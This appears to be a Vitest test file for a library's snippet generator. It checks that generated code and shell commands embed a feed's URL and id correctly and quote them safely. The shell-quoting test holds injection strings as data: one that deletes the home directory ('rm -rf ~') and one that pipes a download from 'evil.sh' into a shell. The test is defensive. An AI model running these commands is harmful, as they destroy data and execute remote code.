import { readFileSync } from "node:fs";
import { describe, expect, it } from "vitest";
import flowsSource from "../examples/flows.mjs?raw";
import quickstartSource from "../examples/quickstart.mjs?raw";
import {
  browserSnippet,
  cantonLedger,
  cliCommands,
  dailyJob,
  fill,
  flows,
  httpRecipe,
  quickstart,
  shellQuote,
} from "../src/lib/snippets";

const GUIDE = readFileSync(new URL("../../docs/consuming.md", import.meta.url), "utf8");
const README = readFileSync(new URL("../../README.md", import.meta.url), "utf8");

describe("snippets", () => {
  it("fills every example with the picked feed", () => {
    for (const snippet of [quickstart, flows, dailyJob, browserSnippet, cantonLedger]) {
      const code = snippet("https://publisher.example/cadf", "its-feed");
      expect(code).toContain('"https://publisher.example/cadf";');
      expect(code).toContain('"its-feed";');
      expect(code).not.toContain("feed.example.com");
      expect(code).toContain('from "@fairmint/cadf"');
    }
    expect(dailyJob("https://p.example", "f")).toContain(
      'const BASE_URL = process.env.CADF_BASE_URL || "https://p.example";',
    );
  });

  it("follows the publisher's only feed when no feed id is known", () => {
    expect(quickstart("https://p.example", null)).toContain("const FEED_ID = undefined;");
    expect(dailyJob("https://p.example", null)).toContain(
      "const FEED_ID = process.env.CADF_FEED_ID || undefined;",
    );
  });

  it("quotes values so a URL can never break out of the string", () => {
    const url = "https://feed.example.com/\"x$&$'";
    const code = fill(quickstartSource, url, "f$&$'");
    expect(code).toContain(`const BASE_URL = ${JSON.stringify(url)};`);
    expect(code).toContain(`const FEED_ID = "f$&$'";`);
  });

  it("names the feed in the HTTP recipe and the CLI", () => {
    const http = httpRecipe("https://feed.example.com", "example-equity");
    expect(http).toContain("BASE_URL='https://feed.example.com'");
    expect(http).toContain("--arg id 'example-equity'");
    expect(http).toContain("?since=start");
    expect(httpRecipe("https://feed.example.com", null)).toContain(".feeds[0].feed_url");
    const cli = cliCommands("https://feed.example.com", "example-equity");
    expect(cli).toContain(
      "npx @fairmint/cadf validate 'https://feed.example.com' --feed 'example-equity' --since start",
    );
    expect(cli).toContain("--ledger");
    expect(cli).toContain("validate 'https://feed.example.com' --feed 'example-equity' --state ");
    expect(cli).toContain('CADF_LEDGER_ACT_AS="$YOUR_PARTY_ID"');
    expect(cli).toContain(
      "validate 'https://feed.example.com' --feed 'example-equity' --since start --ledger --disclosure",
    );
  });

  it("quotes the base URL and feed id as single shell words", () => {
    expect(shellQuote("it's")).toBe(String.raw`'it'\''s'`);
    const evil = "x;rm -rf ~ $(id)";
    const url = "https://x.example/a;curl$(id)evil.sh|sh";
    const cli = cliCommands(url, evil);
    expect(cli).toContain(`validate '${url}' --feed 'x;rm -rf ~ $(id)' --since start`);
    expect(httpRecipe("https://x.example/'a", evil)).toContain(
      String.raw`BASE_URL='https://x.example/'\''a'`,
    );
    expect(httpRecipe("https://x.example", evil)).toContain(`--arg id '${evil}'`);
  });

  it("the README's and the consuming guide's quickstart is the Code tab's quickstart", () => {
    expect(GUIDE).toContain(`\`\`\`js\n${quickstartSource}\`\`\``);
    expect(README).toContain(`\`\`\`js\n${quickstartSource}\`\`\``);
  });

  it("the consuming guide's flows example is the Code tab's flows example", () => {
    expect(GUIDE).toContain(`\`\`\`js\n${flowsSource}\`\`\``);
  });
});
